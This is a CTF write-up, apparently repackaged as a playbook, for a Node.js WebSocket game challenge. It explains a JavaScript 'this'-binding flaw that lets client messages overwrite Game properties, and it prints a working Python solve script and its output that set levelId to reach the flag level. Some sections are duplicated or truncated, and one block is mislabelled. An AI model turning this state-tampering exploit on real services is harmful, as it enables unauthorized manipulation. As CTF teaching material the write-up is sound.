# Hey There!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4C4D3AD4206596E5`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: writeups/web/ttwh/lil-l3ak/ttwh.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/web/ttwh/lil-l3ak/ttwh.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Name: This then what huh? Author: Blorptopia Category: Web Description: Ponies missing :( return if found

## Concept

In JavaScript, when you pass a function reference like game.addListener("message", this.handleMessage), the function loses its original this context. When the Game's EventEmitter later calls that function for a "message" event, it sets the this context to be itself. Because of this, inside MoveRelativeBlock.handleMessage, the keyword this does not refer to the MoveRelativeBlock instance as intended, instead, it refers to the Game instance. This leads to a powerful vulnerability. The line this[axis] = value; isn't modifying a property on the block; it's modifying a property directly on the main Game object. The relevant code is here: backend/blocks.ts (in MoveRelativeBlock)

## Objective

Reproduce the documented solution for Hey There! and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Part 1: Analyzing the Backend
- Part 1: Analyzing the Backend (command 2)
- Part 2: The Vulnerability
- Part 3: Crafting the Exploit

## Tools

python, file

## Phases

### analysis: Part 1: Analyzing the Backend

The first step was to understand the application's core. The source code is a Node.js backend using Express and WebSockets to manage a game. The game state, logic, and level design is all handled server-side in TypeScript. Key Files: backend/game.ts: This is the core of the app, containing the Game class. It controls the game loop (step), loads levels, tracks the cursor position, and uses an EventEmitter to emit game events. backend/blocks.ts: This file defines the instruction blocks. Each block

Documented artifact:
// ...
this.messageListener = (message: object) => {
    if (message.type === "swap") {
        this.handleSwap(message, game);
    }
}
game.addListener("message", this.messageListener);
// ...

### analysis: Part 1: Analyzing the Backend (command 2)

The first step was to understand the application's core. The source code is a Node.js backend using Express and WebSockets to manage a game. The game state, logic, and level design is all handled server-side in TypeScript. Key Files: backend/game.ts: This is the core of the app, containing the Game class. It controls the game loop (step), loads levels, tracks the cursor position, and uses an EventEmitter to emit game events. backend/blocks.ts: This file defines the instruction blocks. Each block

Documented artifact:
// ...
attach(game: Game): void {
    game.addListener(`activeBlock-${this.id}`, this.handleActiveBlock);
    game.addListener("message", this.handleMessage);
}
// ...
private handleMessage(message) {
    // ...
    this[axis] = value;
}
// ...

### analysis: Part 2: The Vulnerability

In JavaScript, when you pass a function reference like game.addListener("message", this.handleMessage), the function loses its original this context. When the Game's EventEmitter later calls that function for a "message" event, it sets the this context to be itself. Because of this, inside MoveRelativeBlock.handleMessage, the keyword this does not refer to the MoveRelativeBlock instance as intended, instead, it refers to the Game instance. This leads to a powerful vulnerability. The line this[ax

Documented artifact:
private handleMessage(message) {
    if (message.type !== "move_relative_set") {
        return;
    }
    let {axis, value} = message;

    // This check is intended to protect the block's properties, but 'this' is the Game object.
    if (!["undefined", "number"].includes(typeof this[axis])) {
        return;
    }
    if (!(typeof value === "number")) {
        return;
    }
    value = Math.min(Math.max(value, -5), 5); // Clamps the value
    this[axis] = value; // Writes to the Game object
}

### exploitation: Part 3: Crafting the Exploit

The goal is to reach Level 3, which contains the FlagBlock. backend/levels.ts: 1. Solve Level 0: The first level is a simple puzzle that requires swapping two blocks to reach the NextLevelBlock. This is done as intended. 2. Enter Level 1: Upon entering Level 1, a MoveRelativeBlock is present on the board. Its attach method is called, and its vulnerable handleMessage function starts listening for messages, with its this context set to the Game instance. 3. Send the Payload: We send a carefully cr

```bash
export function createLevel3(): Block[][] {
    return [
        [
            new PassBlock(),
            new PassBlock(),
            new PassBlock(),
            new FlagBlock()
        ]
    ]
}
```

### analysis: Part 4: The Final Script

The provided solve script executes this logic perfectly.

```python
#!/usr/bin/env python3
import websocket
import json
import threading
import time
import sys

class Exploit:
    """
    Exploits a 'this' context vulnerability in the ttwh CTF challenge.
    The `handleMessage` method in `MoveRelativeBlock` modifies the `Game` instance
    instead of the block instance, allowing us to overwrite `game.levelId` and
    other properties to skip to the flag level.
    """

    def __init__(self, target_url):
        self.ws = websocket.WebSocketApp(
            target_url,
            on_open=self.on_open,
            on_message=self.on_message,
            on_error=self.on_error,
            on_close=self.on_close,
        )
        self.level = -1
        self.level_0_swapped = False
        self.level_1_exploited = False

    def run(self):
        print(f"[*] Connecting to {target_url}...")
        self.ws.run_forever()

    def on_open(self, ws):
        print("[+] WebSocket connection opened.")

    def on_error(self, ws, error):
        print(f"[!] Error: {error}")

    def on_close(self, ws, close_status_code, close_msg):
        print(f"[-] Connection closed: {close_status_code} {close_msg}")

    def on_message(self, ws, message):
        """Main logic handler for incoming WebSocket messages."""
        data = json.loads(message)
        msg_type = data.get("type")

        if msg_type == "level":
            self.level = data["data"]["id"]
            print(f"\n[+] Entered Level {self.level}")

            if self.level == 0 and not self.level_0_swapped:
                self.solve_level_0(data["data"]["state"])
                self.level_0_swapped = True

            elif self.level == 1 and not self.level_1_exploited:
                # The script sends its main payload once it confirms it's on Level 1.
                self.exploit_level_1()
                self.level_1_exploited = True
        
        elif msg_type == "flag":
            self.get_flag(data)

    def send_json(self, data):
        """Sends a dictionary as a JSON string."""
        payload = json.dumps(data)
        self.ws.send(payload)

    def solve_level_0(self, state):
        """
        Finds the slot IDs for the MoveCursorRightBlock and ResetBlock
        and sends a 'swap' message to solve the level.
        """
        print("[*] Solving Level 0...")
        from_slot_id = None
        to_slot_id = None

        for column in state:
            for block in column:
                if block.get("type") == "slot":
                    if block.get("inner", {}).get("type") == "move_cursor_right":
                        from_slot_id = block.get("id")
                    elif block.get("inner", {}).get("type") == "reset":
                        to_slot_id = block.get("id")
        
        if from_slot_id and to_slot_id:
            print(f"[*] Found slots, swapping '{from_slot_id}' with '{to_slot_id}'")
            swap_payload = {
                "type": "swap",
                "from_slot": from_slot_id,
                "to_slot": to_slot_id
            }
            self.send_json(swap_payload)
        else:
            print("[!] Could not find necessary slots to solve Level 0.")
            self.ws.close()

    def exploit_level_1(self):
        """
        Executes the main exploit. The script sets levelId to 2, which causes the
        ResetBlock on Level 1 to load Level 2. It then relies on the NextLevelBlock
        in Level 2 to reach Level 3. A more direct path is setting levelId directly to 3.
        """
        print("[*] Exploiting Level 1 to skip to the flag level...")
        
        # This payload overwrites 'game.levelId' to 2. When a ResetBlock is hit,
        # it will load Level 2. The script's ultimate goal is to hit a NextLevelBlock
        # which increments the levelId to 3. A simpler exploit would be to set this value to 3.
        payload_set_level = {
            "type": "move_relative_set",
            "axis": "levelId",
            "value": 2 
        }

        print("[*] Sending payload to manipulate game state...")
        self.send_json(payload_set_level)
        print("[*] Exploit payload sent. Waiting for flag...")
        
    def get_flag(self, data):
        """Handles the flag message."""
        flag = data.get("data")
        print("\n" + "="*40)
        print(f"[***] FLAG FOUND: {flag}")
        print("="*40)
        self.ws.close()
        sys.exit(0) 

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(f"Usage: python {sys.argv[0]} ws://:")
        sys.exit(1)
    
    target_url = sys.argv[1]
    if not target_url.endswith('/game'):
        if not target_url.endswith('/'):
            target_url += '/'
        target_url += 'game'

    exploit = Exploit(target_url)
    try:
        exploit.run()
    except KeyboardInterrupt:
        print("\n[!] Script interrupted by user.")
        exploit.ws.close()
```

### analysis: Part 4: The Final Script (command 2)

The provided solve script executes this logic perfectly.

```bash
python3 solve.py wss://b2a28f1f-469a-4c01-b50b-0c516fa64e1b.chall.nnsc.tf:443
[*] Connecting to wss://b2a28f1f-469a-4c01-b50b-0c516fa64e1b.chall.nnsc.tf:443/game...
[+] WebSocket connection opened.

[+] Entered Level 0
[*] Solving Level 0...
[*] Found slots, swapping '73f15621-54dc-4e7e-a54a-06de42e66e17' with 'e1b6897e-840b-4add-aa83-8fb7c27b75bb'

[+] Entered Level 0

[+] Entered Level 1
[*] Exploiting Level 1 to skip to the flag level...
[*] Sending payloads to manipulate game state...
[*] Exploit payloads sent. Waiting for flag...

[+] Entered Level 3

========================================
[***] FLAG FOUND: <REDACTED_FLAG>
========================================
[!] Error: 0
[-] Connection closed: None None
```

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `writeups/web/ttwh/lil-l3ak/ttwh.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/web/ttwh/lil-l3ak/ttwh.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
